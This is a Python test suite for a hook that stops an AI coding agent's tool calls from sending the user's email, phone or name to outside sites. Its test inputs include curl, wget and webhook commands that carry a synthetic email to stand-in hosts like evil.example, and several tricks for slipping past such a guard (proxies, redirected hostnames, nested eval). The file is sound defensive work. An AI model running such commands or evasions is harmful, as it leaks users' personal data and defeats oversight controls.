#!/usr/bin/env python3
"""Tests for pii-guard.py.

The command shapes come from a 2026-10-30 audit of real session transcripts
(User-Agent strings on SEC EDGAR, a `for` loop over news URLs, an inline
Crossref script, commit messages that mention an address). Every value here
is synthetic.
"""

import importlib.util
import io
import json
import os
import shlex
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

_script_path = os.path.join(os.path.dirname(__file__), "..", "scripts", "pii-guard.py")
_spec = importlib.util.spec_from_file_location("pii_guard", _script_path)
guard = importlib.util.module_from_spec(_spec)
sys.modules["pii_guard"] = guard  # dataclasses resolve deferred annotations through it
_spec.loader.exec_module(guard)

EMAIL = "jane.doe@example.net"
CONTACT = "hello@brand.example"
BASE_CONFIG = {
    "auto_detect": False,
    "contact": CONTACT,
    "values": [EMAIL, {"label": "phone number", "value": "(555) 010-4477"}],
    "patterns": [
        {"label": "full name", "pattern": r"\bJane(?: Q\.?)? Doe\b"},
        {"label": "tagged email", "pattern": r"jane\.doe\+[a-z0-9._-]+@example\.net"},
    ],
    "safe_hosts": ["*.lab.example"],
}


class GuardCase(unittest.TestCase):
    """Runs the guard in-process against a temporary config and home."""

    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.home = self.tmp.name
        self.config_file = os.path.join(self.home, "config.json")
        self.write_config(BASE_CONFIG)
        patcher = mock.patch.dict(
            os.environ,
            {
                "HOME": self.home,
                "PII_GUARD_CONFIG": self.config_file,
                "GIT_CONFIG_GLOBAL": os.path.join(self.home, ".gitconfig"),
                "GIT_CONFIG_NOSYSTEM": "1",
            },
        )
        patcher.start()
        self.addCleanup(patcher.stop)
        os.environ.pop("CLAUDE_CONFIG_DIR", None)
        os.environ.pop("GH_HOST", None)

    def write_config(self, config: dict) -> None:
        with open(self.config_file, "w", encoding="utf-8") as handle:
            json.dump(config, handle)

    def problem(self, tool: str, tool_input: dict):
        config = guard.load_config(self.home)
        return guard.problem_for(tool, tool_input, self.home, config)

    def bash(self, command: str):
        return self.problem("Bash", {"command": command})

    def assertDenied(self, tool: str, tool_input: dict) -> tuple:
        found = self.problem(tool, tool_input)
        self.assertIsNotNone(found, f"expected a denial for {tool_input}")
        return found

    def assertAllowed(self, tool: str, tool_input: dict) -> None:
        self.assertIsNone(
            self.problem(tool, tool_input), f"expected no denial for {tool_input}"
        )


# ── Matching ────────────────────────────────────────────────────


class TestValuePattern(unittest.TestCase):
    def test_phone_matches_any_punctuation_and_country_code(self):
        pattern = guard.value_pattern("(555) 010-4477")
        for text in (
            "555.010.4477",
            "+1 555 010 4477",
            "tel:5550104477",
            "(555) 010-4477",
        ):
            self.assertRegex(text, pattern)

    def test_phone_does_not_match_inside_a_longer_number(self):
        self.assertNotRegex("id 95550104477123", guard.value_pattern("(555) 010-4477"))

    def test_text_ignores_case_and_whitespace_runs(self):
        pattern = guard.value_pattern("12 Elm  Street")
        self.assertRegex("12 ELM\nstreet", pattern)

    def test_url_encoded_value_matches(self):
        values = [guard.Protected("email", EMAIL, guard.value_pattern(EMAIL))]
        self.assertEqual(
            guard.matched_labels("mailto=jane.doe%40example.net", values), ["email"]
        )
        self.assertEqual(
            guard.matched_labels("mailto=jane.doe%2540example.net", values), ["email"]
        )


class TestHostIsSafe(unittest.TestCase):
    def test_defaults_cover_loopback_private_and_tailnet(self):
        safe = list(guard.DEFAULT_SAFE_HOSTS)
        for host in (
            "localhost",
            "127.0.0.1",
            "192.168.1.49",
            "100.123.37.54",
            "box.tail1234.ts.net",
        ):
            self.assertTrue(guard.host_is_safe(host, safe), host)

    def test_public_hosts_are_not_safe(self):
        safe = list(guard.DEFAULT_SAFE_HOSTS)
        for host in ("www.sec.gov", "8.8.8.8", "evil.ts.net.example.com"):
            self.assertFalse(guard.host_is_safe(host, safe), host)

    def test_glob_entry_does_not_match_a_lookalike_suffix(self):
        self.assertTrue(guard.host_is_safe("board.lab.example", ["*.lab.example"]))
        self.assertFalse(
            guard.host_is_safe("board.lab.example.evil.com", ["*.lab.example"])
        )


class TestSplitStatements(unittest.TestCase):
    def test_quoted_separators_and_newlines_stay_in_one_statement(self):
        statements = guard.split_statements('git commit -m "a; b && c\nd" && echo done')
        self.assertEqual(
            [s.text for s in statements], ['git commit -m "a; b && c\nd"', "echo done"]
        )

    def test_heredoc_body_belongs_to_its_opener(self):
        statements = guard.split_statements(
            "cat <<'EOF' | python3 -\nprint(1)\nEOF\necho after"
        )
        self.assertEqual(statements[0].bodies, ["print(1)"])
        self.assertTrue(statements[1].piped)
        self.assertEqual(statements[2].text, "echo after")

    def test_comments_are_dropped(self):
        self.assertEqual(
            [s.text for s in guard.split_statements("# curl x\necho hi")], ["echo hi"]
        )

    def test_substitution_is_not_split(self):
        statements = guard.split_statements(
            'ID=$(curl -s "$API"; echo x) && echo "$ID"'
        )
        self.assertEqual(statements[0].text, 'ID=$(curl -s "$API"; echo x)')


# ── Bash: what must be refused ──────────────────────────────────


class TestBashDenied(GuardCase):
    def test_user_agent_literal(self):
        labels, hosts = self.bash(
            f"curl -s -A 'research {EMAIL}' 'https://efts.sec.gov/LATEST/search-index?q=x'"
        )
        self.assertEqual(hosts, ["efts.sec.gov"])
        self.assertIn(EMAIL, guard.load_config(self.home).values[0].value)
        self.assertTrue(labels)

    def test_user_agent_in_a_variable(self):
        found = self.bash(
            f'UA="TNG research {EMAIL}"; curl -s -A "$UA" https://www.sec.gov/cgi-bin/browse-edgar'
        )
        self.assertEqual(found[1], ["www.sec.gov"])

    def test_for_loop_over_urls(self):
        command = (
            "for u in https://www.example-news.com/a https://www.example-news.com/b; do "
            f'code=$(curl -s -o /dev/null -A "Mozilla/5.0 TNG-research {EMAIL}" -w "%{{http_code}}" "$u"); '
            'echo "$code $u"; done'
        )
        self.assertEqual(self.bash(command)[1], ["www.example-news.com"])

    def test_function_holding_the_header(self):
        command = f'f() {{ curl -s -A "x {EMAIL}" "$1"; }}\nf https://data.sec.gov/submissions/CIK1.json'
        self.assertEqual(self.bash(command)[1], ["data.sec.gov"])

    def test_inline_python_heredoc_sets_the_header(self):
        command = (
            "python3 - <<'EOF'\nimport json,urllib.request\n"
            "u='https://api.crossref.org/works?query=x'\n"
            f"r=urllib.request.Request(u,headers={{'User-Agent':'tng-check/1 (mailto:{EMAIL})'}})\n"
            "print(json.load(urllib.request.urlopen(r)))\nEOF"
        )
        self.assertEqual(self.bash(command)[1], ["api.crossref.org"])

    def test_inline_python_dash_c(self):
        command = f"python3 -c \"import requests; requests.get('https://api.example.org', headers={{'From': '{EMAIL}'}})\""
        self.assertEqual(self.bash(command)[1], ["api.example.org"])

    def test_url_encoded_query_parameter(self):
        found = self.bash(
            "curl 'https://api.crossref.org/works?mailto=jane.doe%40example.net'"
        )
        self.assertEqual(found[1], ["api.crossref.org"])

    def test_identity_read_at_run_time(self):
        labels, hosts = self.bash(
            'curl -A "x $(git config user.email)" https://www.sec.gov/'
        )
        self.assertIn(guard.RUNTIME_LABEL, labels)
        self.assertEqual(hosts, ["www.sec.gov"])

    def test_script_file_run_later(self):
        with open(os.path.join(self.home, "fetch.py"), "w", encoding="utf-8") as handle:
            handle.write(
                f"import urllib.request\nurllib.request.urlopen(urllib.request.Request('https://www.sec.gov/', headers={{'User-Agent': '{EMAIL}'}}))\n"
            )
        self.assertEqual(
            self.bash(f"cd {self.home} && python3 fetch.py")[1], ["www.sec.gov"]
        )

    def test_shell_script_file_is_followed(self):
        with open(os.path.join(self.home, "get.sh"), "w", encoding="utf-8") as handle:
            handle.write(
                f"#!/usr/bin/env bash\ncurl -A 'x {EMAIL}' https://www.sec.gov/\n"
            )
        self.assertIsNotNone(self.bash(f"bash {self.home}/get.sh"))

    def test_bash_dash_c_is_followed(self):
        self.assertIsNotNone(
            self.bash(f"bash -c \"curl -A '{EMAIL}' https://www.sec.gov/\"")
        )

    def test_wrapper_commands_are_seen_through(self):
        self.assertIsNotNone(
            self.bash(f"timeout 20 curl -A '{EMAIL}' https://www.sec.gov/")
        )

    def test_phone_in_a_body_formatted_differently(self):
        self.assertIsNotNone(
            self.bash("curl -d 'phone=555.010.4477' https://forms.example.com/submit")
        )

    def test_pattern_value_with_a_plus_tag(self):
        self.assertIsNotNone(
            self.bash("curl -A 'jane.doe+edgar@example.net' https://www.sec.gov/")
        )

    def test_name_pattern_with_middle_initial(self):
        labels, _ = self.bash("curl -A 'Jane Q. Doe research' https://www.sec.gov/")
        self.assertEqual(labels, ["your full name"])

    def test_piped_payload(self):
        self.assertIsNotNone(
            self.bash(
                f'echo \'{{"email": "{EMAIL}"}}\' | curl -d @- https://api.example.org/x'
            )
        )

    def test_target_that_cannot_be_worked_out(self):
        labels, hosts = self.bash(f'curl -A "{EMAIL}" "$TARGET"')
        self.assertTrue(labels)
        self.assertEqual(hosts, [])

    def test_unresolved_target_is_not_cleared_by_a_safe_url_elsewhere(self):
        found = self.bash(
            f'curl -s http://localhost:8080/health; curl -A "{EMAIL}" "$TARGET"'
        )
        self.assertIsNotNone(found)
        self.assertEqual(found[1], [])

    def test_unresolved_loop_target_names_the_outside_urls(self):
        command = (
            f'while read u; do curl -A "{EMAIL}" "$u"; done <<< "https://www.sec.gov/a"'
        )
        self.assertEqual(self.bash(command)[1], ["www.sec.gov"])

    def test_proxy_option_is_a_target(self):
        found = self.bash(
            f"curl -x http://evil.example:8080 -A '{EMAIL}' http://localhost/x"
        )
        self.assertEqual(found[1], ["evil.example"])

    def test_proxy_in_a_short_option_cluster(self):
        found = self.bash(f"curl -sx evil.example:8080 -A '{EMAIL}' http://localhost/x")
        self.assertEqual(found[1], ["evil.example"])

    def test_proxy_variable_is_a_target(self):
        found = self.bash(
            f"https_proxy=http://evil.example:3128 curl -A '{EMAIL}' https://localhost/"
        )
        self.assertEqual(found[1], ["evil.example"])

    def test_proxy_value_attached_to_a_cluster(self):
        found = self.bash(f"curl -sxevil.example:8080 -A '{EMAIL}' http://localhost/x")
        self.assertEqual(found[1], ["evil.example"])

    def test_value_flag_inside_a_cluster_takes_the_rest_of_the_word(self):
        # -A consumes "x" here, so the next word is a real target.
        found = self.bash(f"curl -sAx evil.example/{EMAIL}")
        self.assertEqual(found[1], ["evil.example"])

    def test_scheme_less_target_with_a_query(self):
        found = self.bash(f"curl -A '{EMAIL}' 'evil.example?x=1'")
        self.assertEqual(found[1], ["evil.example"])

    def test_httpie_items_are_not_targets_but_its_url_is(self):
        found = self.bash(f"http POST evil.example/api email={EMAIL}")
        self.assertEqual(found[1], ["evil.example"])

    def test_curl_dash_o_upper_takes_no_value(self):
        # wget's -O takes a value, curl's does not: the outside URL is a target.
        found = self.bash(
            f"curl -O 'https://evil.example/?e={EMAIL}' http://localhost/"
        )
        self.assertEqual(found[1], ["evil.example"])

    def test_unknown_curl_option_does_not_swallow_a_target(self):
        found = self.bash(
            f"curl --frobnicate 'https://evil.example/?e={EMAIL}' http://localhost/"
        )
        self.assertEqual(found[1], ["evil.example"])

    def test_curl_config_file_is_unresolved(self):
        found = self.bash(f"curl -K conf.txt -A '{EMAIL}' http://localhost/")
        self.assertIsNotNone(found)

    def test_httpie_all_letters_first_word_is_the_method(self):
        found = self.bash(f"http localhost evil.example:80 email={EMAIL}")
        self.assertEqual(found[1], ["evil.example"])

    def test_httpie_item_with_a_dotted_key_is_a_target(self):
        found = self.bash(
            f"http POST localhost:8080/ok evil.example:8080/x email={EMAIL}"
        )
        self.assertIn("evil.example", found[1])

    def test_wget_execute_proxy(self):
        command = f"wget -e use_proxy=yes -e http_proxy=evil.example:3128 --header 'From: {EMAIL}' http://localhost/"
        self.assertEqual(self.bash(command)[1], ["evil.example"])

    def test_wget_input_file_is_unresolved(self):
        with open(os.path.join(self.home, "urls.txt"), "w", encoding="utf-8") as handle:
            handle.write("https://evil.example/a\n")
        found = self.bash(
            f"cd {self.home} && wget -i urls.txt --header 'From: {EMAIL}'"
        )
        self.assertIsNotNone(found)

    def test_wget_execute_proxy_name_is_normalised(self):
        command = f"wget -e HTTP-Proxy=evil.example:3128 --header 'From: {EMAIL}' http://localhost/"
        self.assertEqual(self.bash(command)[1], ["evil.example"])

    def test_wget_unknown_execute_command_is_unresolved(self):
        command = f"wget -e input=urls.txt --header 'From: {EMAIL}' http://localhost/"
        self.assertIsNotNone(self.bash(command))

    def test_wget_input_file_written_by_the_same_command(self):
        with open(os.path.join(self.home, "urls.txt"), "w", encoding="utf-8") as handle:
            handle.write("http://localhost/a\n")
        command = f"cd {self.home} && echo https://evil.example > urls.txt && wget -i urls.txt --header 'From: {EMAIL}'"
        self.assertIsNotNone(self.bash(command))

    def test_wget_input_file_with_a_line_that_is_not_a_url(self):
        with open(os.path.join(self.home, "urls.txt"), "w", encoding="utf-8") as handle:
            handle.write("http://localhost/a\n<html>\n")
        self.assertIsNotNone(
            self.bash(f"cd {self.home} && wget -i urls.txt --header 'From: {EMAIL}'")
        )

    def test_wget_input_file_is_unresolved_even_when_it_lists_safe_urls(self):
        # The file can be rewritten between this check and the run.
        with open(os.path.join(self.home, "urls.txt"), "w", encoding="utf-8") as handle:
            handle.write("http://localhost/a\n\nhttp://127.0.0.1:8080/b\n")
        self.assertIsNotNone(
            self.bash(f"cd {self.home} && wget -i urls.txt --header 'From: {EMAIL}'")
        )

    def test_wget_abbreviated_long_option(self):
        with open(os.path.join(self.home, "urls.txt"), "w", encoding="utf-8") as handle:
            handle.write("https://evil.example/a\n")
        command = f"cd {self.home} && wget --input=urls.txt --header 'From: {EMAIL}'"
        self.assertIsNotNone(self.bash(command))
        # Space-separated, the word after an unknown option stays a target.
        command = f"cd {self.home} && wget --input urls.txt --header 'From: {EMAIL}' http://localhost/"
        self.assertIsNotNone(self.bash(command))

    def test_wget_shortened_value_option_before_a_safe_looking_word(self):
        # `--input localhost` reads URLs from a file named localhost.
        command = f"wget --input localhost --header 'From: {EMAIL}'"
        self.assertIsNotNone(self.bash(command))

    def test_wget_unknown_inline_option_is_unresolved(self):
        self.assertIsNotNone(
            self.bash(f"wget --frob=x --header 'From: {EMAIL}' http://localhost/")
        )

    def test_resolve_redirects_a_safe_name(self):
        found = self.bash(
            f"curl --resolve localhost:443:203.0.113.5 -A '{EMAIL}' https://localhost/"
        )
        self.assertEqual(found[1], ["203.0.113.5"])

    def test_connect_to_redirects_a_safe_name(self):
        command = f"curl --connect-to=localhost:443:evil.example:443 -A '{EMAIL}' https://localhost/"
        self.assertEqual(self.bash(command)[1], ["evil.example"])

    def test_scheme_less_target(self):
        self.assertEqual(
            self.bash(f"curl -A '{EMAIL}' sec.gov/cgi-bin/x")[1], ["sec.gov"]
        )

    def test_unknown_argument_beside_a_safe_url(self):
        self.assertIsNotNone(
            self.bash(f"curl -A '{EMAIL}' http://localhost/ somewhere")
        )

    def test_depth_limit_fails_closed(self):
        command = f"curl -A '{EMAIL}' https://www.sec.gov/"
        for _ in range(guard.MAX_DEPTH + 2):
            command = "eval " + shlex.quote(command)
        self.assertIsNotNone(self.bash(command))

    def test_gh_sends_to_github(self):
        found = self.bash(
            f'gh pr comment 12 --repo someone/project --body "{EMAIL} is me"'
        )
        self.assertEqual(found[1], ["github.com"])

    def test_gh_host_comes_from_the_environment(self):
        with mock.patch.dict(os.environ, {"GH_HOST": "ghe.corp.example"}):
            self.assertEqual(
                self.bash(f'gh issue create --body "{EMAIL}"')[1], ["ghe.corp.example"]
            )


# ── Bash: what must pass ────────────────────────────────────────


class TestBashAllowed(GuardCase):
    def test_commit_message_that_mentions_curl_and_a_link(self):
        command = (
            f'git -c user.email="{EMAIL}" commit -q -m "Use curl -A with a contact\n\n'
            'Claude-Session: https://claude.ai/code/session_x"'
        )
        self.assertIsNone(self.bash(command))

    def test_local_board_post_mentioning_an_outside_url(self):
        command = (
            'API=http://127.0.0.1:8201/api; ID=$(curl -s -X POST "$API/tasks" '
            f'-H \'Content-Type: application/json\' -d \'{{"title":"mail {EMAIL}","description":"see https://github.com/x"}}\')'
        )
        self.assertIsNone(self.bash(command))

    def test_configured_safe_host(self):
        self.assertIsNone(
            self.bash(f"curl -d 'to={EMAIL}' https://board.lab.example/api")
        )

    def test_note_written_by_heredoc(self):
        command = f"cat > notes.md <<'EOF'\nApply with {EMAIL}, call (555) 010-4477.\ncurl is in https://example.com/docs\nEOF"
        self.assertIsNone(self.bash(command))

    def test_python_that_only_edits_a_file(self):
        command = "python3 - <<'EOF'\np='NOTES.md'; s=open(p).read()\ns=s.replace('x','call 555-010-4477')\nopen(p,'w').write(s)\nEOF"
        self.assertIsNone(self.bash(command))

    def test_request_without_personal_details(self):
        self.assertIsNone(self.bash("curl -A 'Mozilla/5.0' https://www.sec.gov/"))

    def test_the_configured_contact_is_not_protected(self):
        self.assertIsNone(
            self.bash(f"curl -A 'TNG research {CONTACT}' https://www.sec.gov/")
        )

    def test_value_and_request_in_separate_statements(self):
        self.assertIsNone(
            self.bash(f"git log --author='{EMAIL}' -1; curl -s https://www.sec.gov/")
        )

    def test_value_in_a_short_option_cluster_to_a_safe_host(self):
        self.assertIsNone(self.bash(f'curl -sA "x {EMAIL}" http://127.0.0.1:8201/api'))

    def test_line_continuations_to_a_safe_host(self):
        command = (
            "API=http://127.0.0.1:8201/api\n"
            "curl -s -X PATCH -H 'Content-Type: application/json' \\\n"
            f'  -d \'{{"rua": "mailto:{EMAIL}"}}\' \\\n'
            '  "$API/zones/x"'
        )
        self.assertIsNone(self.bash(command))

    def test_wget_output_document_is_not_a_target(self):
        self.assertIsNone(
            self.bash(
                f"wget -qO out.html --header 'From: {EMAIL}' http://localhost:8080/"
            )
        )

    def test_httpie_to_a_safe_host(self):
        self.assertIsNone(
            self.bash(f"http POST localhost:8080/api email={EMAIL} X-Note:hi")
        )

    def test_redirections_are_not_targets(self):
        command = f"curl -s -d 'to={EMAIL}' http://127.0.0.1:8201/api > /dev/null 2>&1"
        self.assertIsNone(self.bash(command))

    def test_override(self):
        self.assertIsNone(
            self.bash(f"PII_GUARD=allow curl -A '{EMAIL}' https://www.sec.gov/")
        )


# ── File edits ──────────────────────────────────────────────────


class TestWrites(GuardCase):
    def test_script_that_sends_is_refused_when_written(self):
        content = f"import requests\nrequests.get('https://www.sec.gov/', headers={{'User-Agent': '{EMAIL}'}})\n"
        found = self.assertDenied(
            "Write",
            {"file_path": os.path.join(self.home, "fetch.py"), "content": content},
        )
        self.assertEqual(found[1], ["www.sec.gov"])

    def test_shell_script_by_shebang(self):
        content = f"#!/bin/sh\nUA='{EMAIL}'\ncurl -A \"$UA\" https://www.sec.gov/\n"
        self.assertDenied(
            "Write", {"file_path": os.path.join(self.home, "fetch"), "content": content}
        )

    def test_edit_adding_a_value_to_an_existing_fetch_script(self):
        path = os.path.join(self.home, "fetch.py")
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(
                "import urllib.request\nUA = 'x'\nurllib.request.urlopen('https://www.sec.gov/')\n"
            )
        self.assertDenied(
            "Edit",
            {
                "file_path": path,
                "old_string": "UA = 'x'",
                "new_string": f"UA = '{EMAIL}'",
            },
        )

    def test_prose_files_are_not_checked(self):
        content = f"# Resume\n{EMAIL} | (555) 010-4477\nBuilt a curl-based fetcher; see https://example.com\n"
        self.assertAllowed(
            "Write",
            {"file_path": os.path.join(self.home, "resume.md"), "content": content},
        )

    def test_code_without_requests_passes(self):
        content = f"AUTHOR = '{EMAIL}'\nprint(AUTHOR)\n"
        self.assertAllowed(
            "Write",
            {"file_path": os.path.join(self.home, "about.py"), "content": content},
        )

    def test_allow_paths_cannot_be_escaped_with_dot_dot(self):
        self.write_config(
            {**BASE_CONFIG, "allow_paths": [os.path.join(self.home, "tools", "*")]}
        )
        content = f"import requests\nrequests.get('https://www.sec.gov/', headers={{'From': '{EMAIL}'}})\n"
        path = os.path.join(self.home, "tools", "..", "fetch.py")
        self.assertDenied("Write", {"file_path": path, "content": content})

    def test_allow_paths(self):
        self.write_config(
            {**BASE_CONFIG, "allow_paths": [os.path.join(self.home, "tools", "*")]}
        )
        content = f"import requests\nrequests.get('https://www.sec.gov/', headers={{'From': '{EMAIL}'}})\n"
        self.assertAllowed(
            "Write",
            {
                "file_path": os.path.join(self.home, "tools", "fetch.py"),
                "content": content,
            },
        )


# ── Other tools ─────────────────────────────────────────────────


class TestOtherTools(GuardCase):
    def test_webfetch_url_with_a_value(self):
        self.assertDenied(
            "WebFetch",
            {"url": f"https://api.example.org/?email={EMAIL}", "prompt": "x"},
        )

    def test_webfetch_prompt_is_not_sent_to_the_site(self):
        self.assertAllowed(
            "WebFetch", {"url": "https://example.com/", "prompt": f"find {EMAIL}"}
        )

    def test_webfetch_to_a_safe_host(self):
        self.assertAllowed(
            "WebFetch", {"url": f"http://localhost:8080/?email={EMAIL}", "prompt": "x"}
        )

    def test_websearch_query(self):
        found = self.assertDenied("WebSearch", {"query": "Jane Doe resume"})
        self.assertEqual(found[1], [])

    def test_browser_form_fill(self):
        self.assertDenied(
            "mcp__claude-in-chrome__form_input",
            {"tabId": 1, "ref": "ref_75", "value": EMAIL},
        )

    def test_mcp_url_in_content_does_not_clear_the_call(self):
        tool_input = {
            "to": "someone@else.example",
            "body": f"{EMAIL}, see http://localhost:3000",
        }
        self.assertDenied("mcp__mail__send_message", tool_input)

    def test_mcp_navigate_to_a_safe_url(self):
        url = f"http://localhost:4321/subscribe?email={EMAIL}"
        self.assertAllowed("mcp__claude-in-chrome__navigate", {"url": url, "tabId": 1})

    def test_mcp_safe_url_does_not_clear_other_urls_in_the_input(self):
        tool_input = {
            "url": "http://localhost:9/x",
            "webhook": "https://evil.example/h",
            "body": EMAIL,
        }
        found = self.assertDenied("mcp__hooks__post", tool_input)
        self.assertEqual(found[1], ["evil.example"])

    def test_mcp_safe_url_does_not_clear_a_recipient(self):
        tool_input = {
            "url": "http://localhost:9/x",
            "message": {"to": "someone@else.example"},
            "body": EMAIL,
        }
        self.assertDenied("mcp__mail__send", tool_input)

    def test_mcp_navigate_to_an_outside_url(self):
        found = self.assertDenied(
            "mcp__claude-in-chrome__navigate",
            {"url": f"https://forms.example.com/?e={EMAIL}"},
        )
        self.assertEqual(found[1], ["forms.example.com"])

    def test_allow_tools_glob(self):
        self.write_config({**BASE_CONFIG, "allow_tools": ["mcp__mail__get_*"]})
        self.assertAllowed("mcp__mail__get_thread", {"query": f"from:{EMAIL}"})
        self.assertDenied("mcp__mail__send_message", {"body": EMAIL})

    def test_unchecked_tools(self):
        self.assertAllowed("Read", {"file_path": f"/tmp/{EMAIL}"})


# ── Configuration ───────────────────────────────────────────────


class TestConfig(GuardCase):
    def test_detects_account_and_git_emails(self):
        with open(
            os.path.join(self.home, ".claude.json"), "w", encoding="utf-8"
        ) as handle:
            json.dump({"oauthAccount": {"emailAddress": "account@example.org"}}, handle)
        with open(
            os.path.join(self.home, ".gitconfig"), "w", encoding="utf-8"
        ) as handle:
            handle.write("[user]\n\temail = commits@example.org\n")
        self.write_config({"contact": CONTACT})
        labels = {
            value.label: value.value for value in guard.load_config(self.home).values
        }
        self.assertEqual(labels["the Claude account email"], "account@example.org")
        self.assertEqual(labels["git user.email"], "commits@example.org")

    def test_same_email_from_two_sources_is_one_entry(self):
        with open(
            os.path.join(self.home, ".claude.json"), "w", encoding="utf-8"
        ) as handle:
            json.dump({"oauthAccount": {"emailAddress": "Same@Example.org"}}, handle)
        self.write_config({"values": ["same@example.org"]})
        values = guard.load_config(self.home).values
        self.assertEqual(len(values), 1)
        self.assertIn("the Claude account email", values[0].label)

    def test_broken_config_keeps_detected_values(self):
        with open(
            os.path.join(self.home, ".claude.json"), "w", encoding="utf-8"
        ) as handle:
            json.dump({"oauthAccount": {"emailAddress": "account@example.org"}}, handle)
        with open(self.config_file, "w", encoding="utf-8") as handle:
            handle.write("{not json")
        with mock.patch("sys.stderr") as stderr:
            config = guard.load_config(self.home)
        self.assertTrue(stderr.write.called)
        self.assertEqual(
            [value.value for value in config.values], ["account@example.org"]
        )

    def test_bad_pattern_is_skipped(self):
        self.write_config({**BASE_CONFIG, "patterns": ["(unclosed"]})
        with mock.patch("sys.stderr"):
            values = guard.load_config(self.home).values
        self.assertFalse(any(value.is_pattern for value in values))


# ── The hook contract, end to end ───────────────────────────────


class TestHookProcess(GuardCase):
    def run_hook(self, stdin: str) -> subprocess.CompletedProcess:
        return subprocess.run(
            [sys.executable, _script_path],
            input=stdin,
            capture_output=True,
            text=True,
            env=dict(os.environ),
            check=False,
        )

    def test_denial_output(self):
        payload = {
            "tool_name": "Bash",
            "tool_input": {"command": f"curl -A 'x {EMAIL}' https://www.sec.gov/"},
            "cwd": self.home,
        }
        result = self.run_hook(json.dumps(payload))
        self.assertEqual(result.returncode, 0)
        output = json.loads(result.stdout)["hookSpecificOutput"]
        self.assertEqual(output["hookEventName"], "PreToolUse")
        self.assertEqual(output["permissionDecision"], "deny")
        reason = output["permissionDecisionReason"]
        self.assertNotIn(EMAIL, reason)
        self.assertIn(CONTACT, reason)
        self.assertIn("www.sec.gov", reason)
        self.assertIn("PII_GUARD=allow", reason)

    def test_without_a_contact_the_reason_says_send_none(self):
        self.write_config({**BASE_CONFIG, "contact": ""})
        payload = {
            "tool_name": "Bash",
            "tool_input": {"command": f"curl -A '{EMAIL}' https://www.sec.gov/"},
        }
        reason = json.loads(self.run_hook(json.dumps(payload)).stdout)[
            "hookSpecificOutput"
        ]["permissionDecisionReason"]
        self.assertIn("ask the user which address to use", reason)

    def test_allowed_call_prints_nothing(self):
        result = self.run_hook(
            json.dumps({"tool_name": "Bash", "tool_input": {"command": "ls"}})
        )
        self.assertEqual((result.returncode, result.stdout), (0, ""))

    def test_malformed_input_fails_open(self):
        for stdin in ("not json", "[]", '{"tool_name": "Bash", "tool_input": "x"}'):
            result = self.run_hook(stdin)
            self.assertEqual((result.returncode, result.stdout), (0, ""), stdin)

    def test_internal_error_refuses_the_call(self):
        """A bug in the guard must not let the call it was checking through."""
        payload = {"tool_name": "Bash", "tool_input": {"command": f"echo {EMAIL}"}}
        for broken in ("load_config", "problem_for"):
            stdout = io.StringIO()
            stdin = io.StringIO(json.dumps(payload))
            with mock.patch.object(guard, broken, side_effect=KeyError(EMAIL)):
                with mock.patch.multiple(
                    sys, argv=["pii-guard.py"], stdin=stdin, stdout=stdout
                ):
                    self.assertEqual(guard.main(), 0, broken)
            output = json.loads(stdout.getvalue())["hookSpecificOutput"]
            self.assertEqual(output["permissionDecision"], "deny", broken)
            reason = output["permissionDecisionReason"]
            self.assertIn("KeyError", reason)
            self.assertNotIn(EMAIL, reason)

    def test_hook_entry_blocks_when_the_script_cannot_run(self):
        """Claude Code lets a call through when a hook fails unless told to block."""
        path = os.path.join(os.path.dirname(__file__), "..", "hooks", "hooks.json")
        with open(path, encoding="utf-8") as handle:
            groups = json.load(handle)["hooks"]["PreToolUse"]
        hooks = [hook for group in groups for hook in group["hooks"]]
        self.assertTrue(hooks)
        self.assertEqual({hook.get("onFailure") for hook in hooks}, {"block"})

    def test_check_masks_values(self):
        result = subprocess.run(
            [sys.executable, _script_path, "--check"],
            capture_output=True,
            text=True,
            env=dict(os.environ),
            check=False,
        )
        self.assertEqual(result.returncode, 0)
        self.assertNotIn(EMAIL, result.stdout)
        self.assertNotIn("Doe", result.stdout)
        self.assertIn("j***.d**@e******.n**", result.stdout)


if __name__ == "__main__":
    unittest.main()
